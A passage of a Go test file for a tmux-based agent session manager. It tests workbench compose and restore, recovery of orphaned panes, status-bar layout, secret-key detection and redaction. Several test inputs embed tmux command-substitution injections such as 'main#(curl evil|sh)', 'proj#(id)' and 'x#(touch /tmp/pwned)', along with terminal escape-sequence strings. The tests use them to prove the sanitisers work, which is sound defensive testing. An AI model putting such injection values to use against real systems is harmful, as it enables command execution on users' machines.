		}); err != nil {
			t.Fatalf("create session %s: %v", n, err)
		}
		return tm.FullSessionName("claude", n)
	}
	a1, a2, b1, b2 := mk("a1"), mk("a2"), mk("b1"), mk("b2")
	all := []string{a1, a2, b1, b2}

	before := make(map[string]string, len(all))
	for _, s := range all {
		pid, err := tm.paneID(s)
		if err != nil {
			t.Fatalf("paneID(%s): %v", s, err)
		}
		before[s] = pid
	}

	projects := []WorkbenchProject{
		{Label: "alpha", Sessions: []string{a1, a2}},
		{Label: "beta", Sessions: []string{b1, b2}},
	}
	comp, err := tm.ComposeProjectWorkbench(projects, "beta", nil)
	if err != nil {
		t.Fatalf("ComposeProjectWorkbench: %v", err)
	}

	for _, s := range all {
		if tm.HasSession(s) {
			t.Errorf("source session %s should be consumed by compose", s)
		}
	}
	wins, err := tm.run("list-windows", "-t", comp.HolderName(), "-F", "#{window_name}")
	if err != nil {
		t.Fatalf("list-windows: %v", err)
	}
	if got := len(strings.Fields(wins)); got != 2 {
		t.Errorf("holder windows = %d, want 2:\n%s", got, wins)
	}
	for _, w := range []string{"alpha", "beta"} {
		out, err := tm.run("list-panes", "-t", comp.HolderName()+":"+w, "-F", "#{pane_id}")
		if err != nil {
			t.Fatalf("list-panes %s: %v", w, err)
		}
		if got := len(strings.Fields(out)); got != 2 {
			t.Errorf("window %s panes = %d, want 2:\n%s", w, got, out)
		}
	}

	if err := comp.Restore(); err != nil {
		t.Fatalf("Restore: %v", err)
	}
	if tm.HasSession(comp.HolderName()) {
		t.Errorf("holder %s should be destroyed after restore", comp.HolderName())
	}
	for _, s := range all {
		if !tm.HasSession(s) {
			t.Errorf("session %s was not restored", s)
			continue
		}
		pid, err := tm.paneID(s)
		if err != nil {
			t.Errorf("paneID(%s) after restore: %v", s, err)
			continue
		}
		if pid != before[s] {
			t.Errorf("session %s pane id changed %s -> %s (process not preserved)", s, before[s], pid)
		}
	}
}

func TestIsSecretEnvKey(t *testing.T) {
	tests := []struct {
		key  string
		want bool
	}{
		{"GEMINI_API_KEY", true},
		{"MCP_TOKEN", true},
		{"VIBEFLOW_TOKEN", true},
		{"GATEWAY_API_KEY", true},
		{"OPENAI_API_KEY", true},
		{"ANTHROPIC_CUSTOM_HEADERS", true},
		{"ANTHROPIC_AUTH_TOKEN", true},
		{"ANTHROPIC_API_KEY", true},
		{"QWEN_CUSTOM_API_KEY_OPENAI_HTTPS_API_Z_AI_API_PAAS_V4", true},
		{"OPENAI_COMPAT_API_KEY_EXAMPLE_VENDOR", true}, // compatible endpoint per-vendor key
		{"OPENAI_BASE_URL", false},
		{"ANTHROPIC_BASE_URL", false},
		{"OPENAI_MODEL", false},
		{"OPENAI_API_KEY_EXTRA", false},
		{"PATH", false},
	}
	for _, tc := range tests {
		if got := isSecretEnvKey(tc.key); got != tc.want {
			t.Errorf("isSecretEnvKey(%q) = %v, want %v", tc.key, got, tc.want)
		}
	}
}

// TestSanitizeTmuxStatusValue verifies the #3289 remediation: externally-sourced
// values interpolated into a tmux status format have their '#' escaped to '##'
// (so tmux never executes "#(...)" or expands "#{...}"/"#[...]"), control chars
// dropped, and length clamped.
func TestSanitizeTmuxStatusValue(t *testing.T) {
	cases := []struct{ name, in, want string }{
		{"command-sub", "main#(curl evil|sh)", "main##(curl evil|sh)"},
		{"format-expand", "a#{x}b", "a##{x#}b"},
		{"style", "c#[fg]d", "c##[fg]d"},
		{"plain", "feature/foo", "feature/foo"},
		{"hash-literal", "feat#123", "feat##123"},
		{"control-chars", "a\nb\x1bc\x7fd", "abcd"},
	}
	for _, tc := range cases {
		if got := sanitizeTmuxStatusValue(tc.in); got != tc.want {
			t.Errorf("%s: sanitizeTmuxStatusValue(%q)=%q, want %q", tc.name, tc.in, got, tc.want)
		}
	}
	// No live "#(" command-substitution survives (escaped "##" collapses to a literal '#').
	if got := sanitizeTmuxStatusValue("x#(touch /tmp/pwned)"); strings.Contains(strings.ReplaceAll(got, "##", ""), "#(") {
		t.Errorf("sanitized value still has a live #(: %q", got)
	}
	// Length is clamped (defence against an over-long branch flooding the status line).
	if got := sanitizeTmuxStatusValue(strings.Repeat("x", 100)); len(got) != 64 {
		t.Errorf("clamp: got len %d, want 64", len(got))
	}
}

// TestConfigureStatusBar_EscapesInjection proves the fix end-to-end: a git branch
// / project name carrying a "#(shell-command)" lands in the tmux status-left /
// status-right with no live "#(" that tmux would execute. Skipped when tmux is
// absent.
func TestConfigureStatusBar_EscapesInjection(t *testing.T) {
	if _, err := exec.LookPath("tmux"); err != nil {
		t.Skip("tmux not installed")
	}
	tm := NewTmuxManager("vftest-statusinj-" + itoa(os.Getpid()))
	_, _ = tm.run("kill-server")
	defer func() { _, _ = tm.run("kill-server") }()
	if err := tm.EnsureServer(); err != nil {
		t.Skipf("cannot start tmux server: %v", err)
	}
	if _, err := tm.run("new-session", "-d", "-s", "vibeflow_inj"); err != nil {
		t.Skipf("cannot create tmux session: %v", err)
	}
	if err := tm.ConfigureStatusBar("vibeflow_inj", StatusBarOpts{
		Provider: "claude",
		Branch:   "main#(touch /tmp/vf_should_not_exist)",
		Project:  "proj#(id)",
		// Persona joined the same format string in #4535, so it is covered by
		// the same end-to-end injection proof.
		Persona: "pe#(touch /tmp/vf_persona_should_not_exist)",
	}); err != nil {
		t.Fatalf("ConfigureStatusBar: %v", err)
	}
	for _, opt := range []string{"status-left", "status-right"} {
		out, err := tm.run("show-options", "-t", "vibeflow_inj", opt)
		if err != nil {
			t.Fatalf("show-options %s: %v", opt, err)
		}
		// After collapsing the escaped "##", no live "#(" may remain (tmux would
		// otherwise run it as a shell command on every status refresh).
		if strings.Contains(strings.ReplaceAll(out, "##", ""), "#(") {
			t.Errorf("%s has a live #( command-substitution: %q", opt, out)
		}
	}
}

// TestWorkbenchRestore_PartialFailureKeepsStrandedPane verifies the #3277 fix: a
// per-source Restore failure must NOT let the trailing kill-session destroy the
// stranded agent pane. It injects a real failure via a session-name collision.
// Skipped when tmux is absent.
func TestWorkbenchRestore_PartialFailureKeepsStrandedPane(t *testing.T) {
	if _, err := exec.LookPath("tmux"); err != nil {
		t.Skip("tmux not installed")
	}
	tm := NewTmuxManager("vftest-restore-partial-" + itoa(os.Getpid()))
	_, _ = tm.run("kill-server")
	defer func() { _, _ = tm.run("kill-server") }()
	if err := tm.EnsureServer(); err != nil {
		t.Skipf("cannot start tmux server: %v", err)
	}

	dir := t.TempDir()
	names := []string{"a", "b"}
	full := make([]string, len(names))
	for i, n := range names {
		if err := tm.CreateSessionWithOpts(SessionOpts{
			Name: n, Provider: "claude", WorkDir: dir, Command: "sleep 300",
		}); err != nil {
			t.Fatalf("create session %s: %v", n, err)
		}
		full[i] = tm.FullSessionName("claude", n)
	}
	strandedPane, err := tm.paneID(full[0])
	if err != nil {
		t.Fatalf("paneID(%s): %v", full[0], err)
	}

	comp, err := tm.ComposeWorkbench(full, nil)
	if err != nil {
		t.Fatalf("ComposeWorkbench: %v", err)
	}

	// Inject a Restore failure for source a: pre-create a session with a's name
	// so Restore's `new-session -s <a>` collides and a's pane is left stranded.
	if _, err := tm.run("new-session", "-d", "-s", full[0]); err != nil {
		t.Fatalf("inject collision session: %v", err)
	}

	// Restore must report the partial failure but MUST NOT kill the holder.
	if err := comp.Restore(); err == nil {
		t.Fatal("Restore should return an error on partial failure")
	}
	if !tm.HasSession(comp.HolderName()) {
		t.Fatal("holder was killed on partial failure — stranded agent pane destroyed (#3277 regression)")
	}
	// The stranded agent pane survives inside the un-killed holder.
	out, err := tm.run("list-panes", "-s", "-t", comp.HolderName(), "-F", "#{pane_id}")
	if err != nil {
		t.Fatalf("list-panes holder: %v", err)
	}
	if !strings.Contains(out, strandedPane) {
		t.Errorf("stranded pane %s not found in holder (destroyed?):\n%s", strandedPane, out)
	}
	// The other source still restored successfully.
	if !tm.HasSession(full[1]) {
		t.Errorf("source %s should have been restored despite the partial failure", full[1])
	}
}

// TestSanitizeWorkbenchTitle verifies the #3286 remediation: control/escape
// characters are stripped from server-influenced workbench pane titles.
func TestSanitizeWorkbenchTitle(t *testing.T) {
	in := "red\x1b[31mtext\x1b\n\r\ttab\x7fdel\x1b]0;osc\x07end"
	got := sanitizeWorkbenchTitle(in)
	if strings.ContainsAny(got, "\x1b\n\r\t\x07\x7f") {
		t.Errorf("control/escape chars not stripped: %q", got)
	}
	for _, r := range got {
		if !unicode.IsPrint(r) {
			t.Errorf("non-printable rune %U survived in %q", r, got)
		}
	}
	// Plain text, spaces and the "·" separator are preserved unchanged.
	if got := sanitizeWorkbenchTitle("titan · demo · main"); got != "titan · demo · main" {
		t.Errorf("plain title changed: %q", got)
	}
	// Length is clamped.
	if got := sanitizeWorkbenchTitle(strings.Repeat("x", 200)); len(got) != 80 {
		t.Errorf("clamp: got len %d, want 80", len(got))
	}
}

// TestWorkbenchHeader_StripsControlChars proves both the metadata path
// (workbenchHeader) and the fallback path (workbenchPaneTitle) neutralize
// escape sequences from server-influenced components (#3286).
func TestWorkbenchHeader_StripsControlChars(t *testing.T) {
	got := workbenchHeader("tit\x1b[31man", "de\nmo", "ma\rin")
	if strings.ContainsAny(got, "\x1b\n\r") {
		t.Errorf("workbenchHeader leaked control chars: %q", got)
	}
	if clean := workbenchHeader("titan", "demo", "main"); clean != "titan · demo · main" {
		t.Errorf("clean header = %q, want \"titan · demo · main\"", clean)
	}
	if got := workbenchPaneTitle("vibeflow_claude-a\x1b[2Jb"); strings.ContainsAny(got, "\x1b") {
		t.Errorf("workbenchPaneTitle leaked ESC: %q", got)
	}
}

// statusLeftAt expands a session's status-left format against a real tmux server
// at the given window width. The format is only meaningful once tmux evaluates
// it, so asserting on the raw format string would prove nothing about what the
// user actually sees (issue #4671).
func statusLeftAt(t *testing.T, tm *TmuxManager, width int, opts StatusBarOpts) string {
	t.Helper()
	name := "vibeflow_w" + itoa(width)
	if _, err := tm.run("new-session", "-d", "-s", name, "-x", itoa(width), "-y", "24"); err != nil {
		t.Skipf("cannot create tmux session: %v", err)
	}
	if err := tm.ConfigureStatusBar(name, opts); err != nil {
		t.Fatalf("ConfigureStatusBar: %v", err)
	}
	out, err := tm.run("display-message", "-t", name, "-p", "-F", "#{E:status-left}")
	if err != nil {
		t.Fatalf("expand status-left: %v", err)
	}
	return out
}

func itoa(n int) string {
	if n == 0 {
		return "0"
	}
	var b []byte
	for n > 0 {
		b = append([]byte{byte('0' + n%10)}, b...)
		n /= 10
	}
	return string(b)
}

// TestStatusBar_WidthTiers is the acceptance check for #4671: a shrinking
// terminal must drop the LEAST identifying field first and never render a
// half-formed bar. Asserted against a real tmux server at four widths, because
// the tier logic lives in a tmux format and only tmux can evaluate it.
func TestStatusBar_WidthTiers(t *testing.T) {
	if _, err := exec.LookPath("tmux"); err != nil {
		t.Skip("tmux not installed")
	}
	tm := NewTmuxManager("vftest-tiers-" + itoa(os.Getpid()))
	_, _ = tm.run("kill-server")
	defer func() { _, _ = tm.run("kill-server") }()
	if err := tm.EnsureServer(); err != nil {
		t.Skipf("cannot start tmux server: %v", err)
	}

	opts := StatusBarOpts{
		Provider:     "claude",
		Branch:       "feat/dead-pane",
		Project:      "vibeflow-cli",
		Persona:      "principal_engineer",
		WorktreePath: "/tmp/wt",
	}

	for _, tc := range []struct {
		width        int
		wantVisible  []string
		wantAbsent   []string
		wantWorktree bool
	}{
		// Persona always survives: it is the field that tells two panes apart.
		{width: 60, wantVisible: []string{"principal_engineer"},
			wantAbsent: []string{"vibeflow-cli", "feat/dead-pane"}},
		{width: 80, wantVisible: []string{"principal_engineer", "vibeflow-cli"},
			wantAbsent: []string{"feat/dead-pane"}},
		{width: 120, wantVisible: []string{"principal_engineer", "vibeflow-cli", "feat/dead-pane"},
			wantWorktree: true},
		// Widest tier also brings back the provider, the lowest-value field.
		{width: 200, wantVisible: []string{"principal_engineer", "vibeflow-cli", "feat/dead-pane", "claude"},
			wantWorktree: true},
	} {
		t.Run("width="+itoa(tc.width), func(t *testing.T) {
			got := statusLeftAt(t, tm, tc.width, opts)
			for _, want := range tc.wantVisible {
				if !strings.Contains(got, want) {
					t.Errorf("width %d: missing %q in %q", tc.width, want, got)
				}
			}
			for _, absent := range tc.wantAbsent {
				if strings.Contains(got, absent) {
					t.Errorf("width %d: %q should have been dropped, got %q", tc.width, absent, got)
				}
			}
			if gotWt := strings.Contains(got, "[wt]"); gotWt != tc.wantWorktree {
				t.Errorf("width %d: worktree marker = %v, want %v (%q)", tc.width, gotWt, tc.wantWorktree, got)
			}
			// A conditional that failed to parse leaves its raw syntax on screen.
			if strings.Contains(got, "#{") || strings.Contains(got, "#{?") {
				t.Errorf("width %d: unexpanded format leaked into output: %q", tc.width, got)
			}
		})
	}

	t.Run("no worktree means no marker", func(t *testing.T) {
		plain := opts
		plain.WorktreePath = ""
		if got := statusLeftAt(t, tm, 150, plain); strings.Contains(got, "[wt]") {
			t.Errorf("non-worktree session shows the marker: %q", got)
		}
	})
}

// TestStatusBar_StructuralCharactersAreLiteral covers the blocker recorded on
// #4671: once values sit inside #{?...} conditionals, ',' and '}' are STRUCTURAL.
// An unescaped comma truncates the bar at the first comma and an unescaped brace
// terminates the conditional early, leaking raw format text.
func TestStatusBar_StructuralCharactersAreLiteral(t *testing.T) {
	if _, err := exec.LookPath("tmux"); err != nil {
		t.Skip("tmux not installed")
	}
	tm := NewTmuxManager("vftest-struct-" + itoa(os.Getpid()))
	_, _ = tm.run("kill-server")
	defer func() { _, _ = tm.run("kill-server") }()
	if err := tm.EnsureServer(); err != nil {
		t.Skipf("cannot start tmux server: %v", err)
	}

	got := statusLeftAt(t, tm, 200, StatusBarOpts{
		Provider: "claude",
		Branch:   "feat/comma,brace}branch",
		Project:  "proj,with}chars",
		Persona:  "dev",
	})

	for _, want := range []string{"proj,with}chars", "feat/comma,brace}branch"} {
		if !strings.Contains(got, want) {
			t.Errorf("structural characters mangled: want %q inside %q", want, got)
		}
	}
	// The branch segment is the last conditional before the provider one, so a
	// swallowed comma would take the rest of the bar with it.
	if !strings.Contains(got, "claude") {
		t.Errorf("a structural character truncated the bar: %q", got)
	}
}

func TestRedactSpawnArg_OpenAICompatKey(t *testing.T) {
	// Both the per-vendor slot and the OPENAI_API_KEY it is mapped to at spawn
	// must be masked in the spawn log.
	for _, arg := range []string{"OPENAI_COMPAT_API_KEY_EXAMPLE_VENDOR=sk-vendor", "OPENAI_API_KEY=sk-vendor"} {
		got := redactSpawnArg(arg)
		if strings.Contains(got, "sk-vendor") || !strings.HasSuffix(got, "=<redacted>") {
			t.Errorf("redactSpawnArg(%q) = %q, want value redacted", arg, got)
		}
	}
}

// HasSession must match the exact session name: tmux resolves a bare -t target
// by prefix, so vibeflow_claude-feat would match vibeflow_claude-feat-2 once the
// former is gone, and workbench Restore would move the pane into the sibling.
func TestComposeWorkbench_RestoreIgnoresPrefixSibling(t *testing.T) {
	if _, err := exec.LookPath("tmux"); err != nil {
		t.Skip("tmux not installed")
	}
	tm := NewTmuxManager("vftest-workbench-prefix-" + itoa(os.Getpid()))
	_, _ = tm.run("kill-server")
	defer func() { _, _ = tm.run("kill-server") }()
	if err := tm.EnsureServer(); err != nil {
		t.Skipf("cannot start tmux server: %v", err)
	}
	dir := t.TempDir()
	for _, n := range []string{"feat", "feat-2", "other"} {
		if err := tm.CreateSessionWithOpts(SessionOpts{Name: n, Provider: "claude", WorkDir: dir, Command: "sleep 300"}); err != nil {
			t.Fatalf("create session %s: %v", n, err)
		}
	}
	feat, sib, other := tm.FullSessionName("claude", "feat"), tm.FullSessionName("claude", "feat-2"), tm.FullSessionName("claude", "other")
	featPane, err := tm.paneID(feat)
	if err != nil {
		t.Fatalf("paneID(%s): %v", feat, err)
	}

	comp, err := tm.ComposeWorkbench([]string{feat, other}, nil)
	if err != nil {
		t.Fatalf("ComposeWorkbench: %v", err)
	}
	if err := comp.Restore(); err != nil {
		t.Errorf("Restore: %v", err)
	}

	out, _ := tm.run("list-panes", "-a", "-F", "#{session_name} #{pane_id}")
	if !strings.Contains(out, feat+" "+featPane+"\n") && !strings.HasSuffix(out, feat+" "+featPane) {
		t.Errorf("session %s not restored with its pane %s:\n%s", feat, featPane, out)
	}
	if n := strings.Count(out, sib+" "); n != 1 {
		t.Errorf("sibling %s has %d panes, want 1:\n%s", sib, n, out)
	}
}

func TestHasSession_ExactName(t *testing.T) {
	if _, err := exec.LookPath("tmux"); err != nil {
		t.Skip("tmux not installed")
	}
	tm := NewTmuxManager("vftest-hassession-exact-" + itoa(os.Getpid()))
	_, _ = tm.run("kill-server")
	defer func() { _, _ = tm.run("kill-server") }()
	if err := tm.EnsureServer(); err != nil {
		t.Skipf("cannot start tmux server: %v", err)
	}
	if err := tm.CreateSessionWithOpts(SessionOpts{Name: "feat-2", Provider: "claude", WorkDir: t.TempDir(), Command: "sleep 300"}); err != nil {
		t.Fatal(err)
	}
	if tm.HasSession(tm.FullSessionName("claude", "feat")) {
		t.Error("HasSession matched a prefix of an existing session name")
	}
	if !tm.HasSession(tm.FullSessionName("claude", "feat-2")) {
		t.Error("HasSession missed the exact session")
	}
}

// The session list preview shows the agent's pane even when another pane of
// its window has focus, such as Vera's history list or a user's split shell.
func TestCapturePaneOutputShowsAgentPaneNotFocusedPane(t *testing.T) {
	if _, err := exec.LookPath("tmux"); err != nil {
		t.Skip("tmux not installed")
	}
	withTempRoot(t)
	tm := NewTmuxManager(fmt.Sprintf("vftest-capture-%d", os.Getpid()))
	t.Cleanup(func() { _, _ = tm.run("kill-server") })
	dir := t.TempDir()
	if err := tm.CreateSessionWithOpts(SessionOpts{Name: "cap", Provider: "claude", WorkDir: dir, Command: "echo AGENT-PANE; exec sleep 60"}); err != nil {
		t.Fatal(err)
	}
	full := tm.FullSessionName("claude", "cap")
	if _, err := tm.run("split-window", "-h", "-t", full, "-c", dir, "echo OTHER-PANE; exec sleep 60"); err != nil {
		t.Fatal(err) // Without -d the new pane takes focus.
	}
	deadline := time.Now().Add(5 * time.Second)
	for {
		out, err := tm.CapturePaneOutput(full, 20)
		if err == nil && strings.Contains(out, "AGENT-PANE") {
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("preview shows the focused pane instead of the agent's: %q %v", out, err)
		}
		time.Sleep(50 * time.Millisecond)
	}
}

// tmux explains its failures on stderr; `vibeflow kill` must show why, not
// only "exit status 1".
func TestKillSessionErrorCarriesTmuxMessage(t *testing.T) {
	if _, err := exec.LookPath("tmux"); err != nil {
		t.Skip("tmux not installed")
	}
	tm := NewTmuxManager(fmt.Sprintf("vftest-kill-%d", os.Getpid()))
	if _, err := tm.run("new-session", "-d", "-s", "keep"); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _, _ = tm.run("kill-server") })
	err := tm.KillSession("missing")
	if err == nil || !strings.Contains(err.Error(), "can't find session") {
		t.Fatalf("kill error lacks tmux's reason: %v", err)
	}
}

var orphanFixtureSeq int // gives each fixture its own short socket name

// orphanedWorkbenchFixture starts an isolated tmux server with the named claude
// sessions, composes them into a workbench, and drops the composition — the
// state a TUI crash while composed leaves behind (#3310). It returns the manager,
// the full session names and each session's agent pane id before compose.
func orphanedWorkbenchFixture(t *testing.T, names ...string) (*TmuxManager, []string, map[string]string) {
	t.Helper()
	if _, err := exec.LookPath("tmux"); err != nil {
		t.Skip("tmux not installed")
	}
	orphanFixtureSeq++
	tm := NewTmuxManager("vftest-orphan-wb-" + itoa(os.Getpid()) + "-" + itoa(orphanFixtureSeq))
	_, _ = tm.run("kill-server")
	t.Cleanup(func() { _, _ = tm.run("kill-server") })
	if err := tm.EnsureServer(); err != nil {
		t.Skipf("cannot start tmux server: %v", err)
	}
	dir := t.TempDir()
	full := make([]string, len(names))
	before := make(map[string]string, len(names))
	for i, n := range names {
		if err := tm.CreateSessionWithOpts(SessionOpts{Name: n, Provider: "claude", WorkDir: dir, Command: "sleep 300"}); err != nil {
			t.Fatalf("create session %s: %v", n, err)
		}
		full[i] = tm.FullSessionName("claude", n)
		pid, err := tm.paneID(full[i])
		if err != nil {
			t.Fatalf("paneID(%s): %v", full[i], err)
		}
		before[full[i]] = pid
	}
	if _, err := tm.ComposeWorkbench(full, nil); err != nil {
		t.Fatalf("ComposeWorkbench: %v", err)
	}
	// The composing process "crashed": hand ownership to a PID that has exited.
	dead := exec.Command("true")
	if err := dead.Run(); err != nil {
		t.Fatalf("run true: %v", err)
	}
	if _, err := tm.run("set-option", "-t", workbenchHolderName, workbenchOwnerOption, itoa(dead.Process.Pid)); err != nil {
		t.Fatalf("set dead owner: %v", err)
	}
	return tm, full, before
}

func TestRecoverOrphanedWorkbench_ReturnsEveryStrandedPaneToItsSession(t *testing.T) {
	tm, full, before := orphanedWorkbenchFixture(t, "a", "b", "c")

	recovered, err := tm.RecoverOrphanedWorkbench(workbenchHolderName)
	if err != nil {
		t.Fatalf("RecoverOrphanedWorkbench: %v", err)
	}
	if len(recovered) != len(full) {
		t.Fatalf("recovered %v, want all of %v", recovered, full)
	}
	for _, fn := range full {
		pid, err := tm.paneID(fn)
		if err != nil {
			t.Fatalf("session %s not recovered: %v", fn, err)
		}
		if pid != before[fn] {
			t.Errorf("%s pane = %s, want original %s (agent process must survive)", fn, pid, before[fn])
		}
	}
	if tm.HasSession(workbenchHolderName) {
		t.Error("empty holder must be destroyed after recovery")
	}
}

func TestRecoverOrphanedWorkbench_PaneWithoutOriginStaysAndHolderSurvives(t *testing.T) {
	tm, full, before := orphanedWorkbenchFixture(t, "a", "b")
	// A pane with no recorded origin cannot be placed; it must not be killed.
	if _, err := tm.run("set-option", "-p", "-u", "-t", before[full[1]], "@vibeflow_session"); err != nil {
		t.Fatalf("clear origin: %v", err)
	}

	recovered, err := tm.RecoverOrphanedWorkbench(workbenchHolderName)
	if err == nil {
		t.Fatal("want an error reporting the pane left in the holder")
	}
	if len(recovered) != 1 || recovered[0] != full[0] {
		t.Fatalf("recovered %v, want only %s", recovered, full[0])
	}
	if !tm.HasSession(workbenchHolderName) {
		t.Fatal("holder still holding a live pane must not be killed")
	}
	if owner, _ := tm.run("display-message", "-p", "-t", before[full[1]], "#{session_name}"); strings.TrimSpace(owner) != workbenchHolderName {
		t.Errorf("unplaceable pane moved to %q, want it left in the holder", strings.TrimSpace(owner))
	}
}

func TestRecoverOrphanedWorkbench_LiveOwnerIsLeftAlone(t *testing.T) {
	tm, _, _ := orphanedWorkbenchFixture(t, "a", "b")
	// A refresh racing a compose in this process sees an unattached holder; the
	// owner stamp must keep it from dismantling the workbench being opened.
	if _, err := tm.run("set-option", "-t", workbenchHolderName, workbenchOwnerOption, itoa(os.Getpid())); err != nil {
		t.Fatalf("set live owner: %v", err)
	}
	recovered, err := tm.RecoverOrphanedWorkbench(workbenchHolderName)
	if err != nil || recovered != nil {
		t.Fatalf("live workbench: recovered %v, err %v; want neither", recovered, err)
	}
	if n := tm.sessionPaneCount(workbenchHolderName); n != 2 {
		t.Errorf("holder panes = %d, want 2 (untouched)", n)
	}
}

func TestComposeWorkbench_StampsOwnerPID(t *testing.T) {
	tm, _, _ := orphanedWorkbenchFixture(t, "a", "b")
	_, _ = tm.run("kill-session", "-t", workbenchHolderName)
	if err := tm.createWorkbenchHolder(workbenchHolderName); err != nil {
		t.Fatalf("createWorkbenchHolder: %v", err)
	}
	out, err := tm.run("show-options", "-v", "-t", workbenchHolderName, workbenchOwnerOption)
	if err != nil || strings.TrimSpace(out) != itoa(os.Getpid()) {
		t.Fatalf("owner = %q (%v), want this process %d", strings.TrimSpace(out), err, os.Getpid())
	}
	if !tm.workbenchOwnerAlive(workbenchHolderName) {
		t.Error("holder owned by this process must count as live")
	}
}

func TestRecoverOrphanedWorkbench_MissingHolderReturnsError(t *testing.T) {
	tm, _, _ := orphanedWorkbenchFixture(t, "a", "b")
	if _, err := tm.RecoverOrphanedWorkbench("vibeflow_no-such-holder"); err == nil {
		t.Fatal("want an error for a holder that does not exist")
	}
}

func TestRefreshSessions_RecoversUnattachedOrphanedHolder(t *testing.T) {
	tm, full, _ := orphanedWorkbenchFixture(t, "a", "b")
	m := Model{tmux: tm, config: &Config{}}

	msg := m.refreshSessions().(sessionsMsg)
	if msg.err != nil {
		t.Fatalf("refreshSessions: %v", msg.err)
	}
	got := map[string]bool{}
	for _, r := range msg.sessions {
		got[sessionPrefix+r.Name] = true
	}
	for _, fn := range full {
		if !got[fn] {
			t.Errorf("stranded session %s missing from the list after refresh (rows: %v)", fn, msg.sessions)
		}
	}
}

func TestRefreshSessions_WorkbenchActive_LeavesHolderAlone(t *testing.T) {
	tm, _, _ := orphanedWorkbenchFixture(t, "a", "b")
	m := Model{tmux: tm, config: &Config{}, workbenchActive: true}

	msg := m.refreshSessions().(sessionsMsg)
	if msg.err != nil {
		t.Fatalf("refreshSessions: %v", msg.err)
	}
	if len(msg.sessions) != 0 {
		t.Errorf("an in-flight workbench must not be dismantled; rows = %v", msg.sessions)
	}
	if n := tm.sessionPaneCount(workbenchHolderName); n != 2 {
		t.Errorf("holder panes = %d, want 2 (untouched)", n)
	}
}

func TestRecoverOrphanedWorkbenchRow_AttachedHolderIsLeftAlone(t *testing.T) {
	tm, _, _ := orphanedWorkbenchFixture(t, "a", "b")
	m := Model{tmux: tm, config: &Config{}}
	// An attached holder is a live workbench (another TUI or a VS Code client).
	if got := m.recoverOrphanedWorkbench([]TmuxSession{{Name: workbenchHolderName, Attached: true}}); got != nil {
		t.Fatalf("recovered %v from an attached holder, want nothing", got)
	}
	if n := tm.sessionPaneCount(workbenchHolderName); n != 2 {
		t.Errorf("holder panes = %d, want 2 (untouched)", n)
	}
}

// TestPrivateCommand_KeepsSecretsOffArgv proves the spawn's tmux client argv
// carries no env value (#4603): argv is readable by every local user via the
// process table, so MCP_TOKEN must travel only on stdin.
func TestPrivateCommand_KeepsSecretsOffArgv(t *testing.T) {
	const secret = "eyJhbGciOiJSUzI1NiJ9.secret-token"
	tm := NewTmuxManager("vftest-private")
	cmd := tm.privateCommand("new-session", "-d", "-s", "x", "-e", "MCP_TOKEN="+secret, "claude")
	if got, want := strings.Join(cmd.Args[1:], " "), "-L vftest-private start-server ; source-file -"; got != want {
		t.Fatalf("argv = %q, want %q", got, want)
	}
	for _, a := range cmd.Args {
		if strings.Contains(a, secret) {
			t.Fatalf("secret leaked into argv: %q", cmd.Args)
		}
	}
	stdin, err := io.ReadAll(cmd.Stdin)
	if err != nil || !strings.Contains(string(stdin), secret) {
		t.Fatalf("stdin = %q (%v), want it to carry the command", stdin, err)
	}
}

// TestCreateSessionWithOpts_EnvSurvivesStdinTransport proves values that tmux's
// parser would otherwise interpret ($, quotes, backslashes, ;, newlines) reach
// the session and the agent process byte for byte, and that spawn errors still
// surface.
func TestCreateSessionWithOpts_EnvSurvivesStdinTransport(t *testing.T) {
	if _, err := exec.LookPath("tmux"); err != nil {
		t.Skip("tmux not installed")
	}
	tm := NewTmuxManager("vftest-private-" + itoa(os.Getpid()))
	_, _ = tm.run("kill-server")
	defer func() { _, _ = tm.run("kill-server") }()
	if err := tm.EnsureServer(); err != nil {
		t.Skipf("cannot start tmux server: %v", err)
	}
	dir := t.TempDir()
	// Values are os.Expand-ed before tmux sees them; "$ " and a trailing "$"
	// survive that, so they check tmux leaves a literal $ alone.
	tricky := "a\"b'c$ \\d; e #f {g}\nline2\ttab ~h$"
	out := filepath.Join(dir, "env.out")
	if err := tm.CreateSessionWithOpts(SessionOpts{
		Name: "s", Provider: "claude", WorkDir: dir,
		Env:     map[string]string{"MCP_TOKEN": "eyJ.tok-en_1", "VF_TRICKY": tricky},
		Command: `printf '%s' "$VF_TRICKY" > ` + shellQuote(out) + `; sleep 30`,
	}); err != nil {
		t.Fatalf("CreateSessionWithOpts: %v", err)
	}
	full := tm.FullSessionName("claude", "s")
	got, err := tm.run("show-environment", "-t", full, "MCP_TOKEN")
	if err != nil || strings.TrimSpace(got) != "MCP_TOKEN=eyJ.tok-en_1" {
		t.Errorf("session MCP_TOKEN = %q (%v)", strings.TrimSpace(got), err)
	}
	var seen []byte
	for i := 0; i < 50; i++ {
		if seen, err = os.ReadFile(out); err == nil && len(seen) > 0 {
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	if string(seen) != tricky {
		t.Errorf("agent saw VF_TRICKY = %q, want %q", seen, tricky)
	}
	if err := tm.CreateSessionWithOpts(SessionOpts{Name: "s", Provider: "claude", WorkDir: dir, Command: "true"}); err == nil {
		t.Error("duplicate session must still fail")
	}
}

// TestComposeWorkbench_StaleHolderAgentsAreRecoveredNotKilled is the #7681
// regression: composing over a crashed workbench used to kill-session the old
// holder and every agent stranded inside it.
func TestComposeWorkbench_StaleHolderAgentsAreRecoveredNotKilled(t *testing.T) {
	tm, full, before := orphanedWorkbenchFixture(t, "a", "b")

	comp, err := tm.ComposeWorkbench(full, nil)
	if err != nil {
		t.Fatalf("ComposeWorkbench over a stale holder: %v", err)
	}
	live := livePanes(t, tm)
	for _, fn := range full {
		if live[before[fn]] != workbenchHolderName {
			t.Errorf("agent pane %s of %s is in %q, want it alive in the new workbench", before[fn], fn, live[before[fn]])
		}
	}
	if err := comp.Restore(); err != nil {
		t.Fatalf("Restore: %v", err)
	}
	for _, fn := range full {
		if pid, err := tm.paneID(fn); err != nil || pid != before[fn] {
			t.Errorf("%s pane = %q (%v), want original %s", fn, pid, err, before[fn])
		}
	}
}

func TestComposeWorkbench_LiveOwnedHolderIsRefusedAndKept(t *testing.T) {
	for _, project := range []bool{false, true} {
		tm, full, _ := orphanedWorkbenchFixture(t, "a", "b")
		// Another running TUI on this socket owns a live workbench.
		if _, err := tm.run("set-option", "-t", workbenchHolderName, workbenchOwnerOption, itoa(os.Getpid())); err != nil {
			t.Fatalf("set live owner: %v", err)
		}
		var err error
		if project {
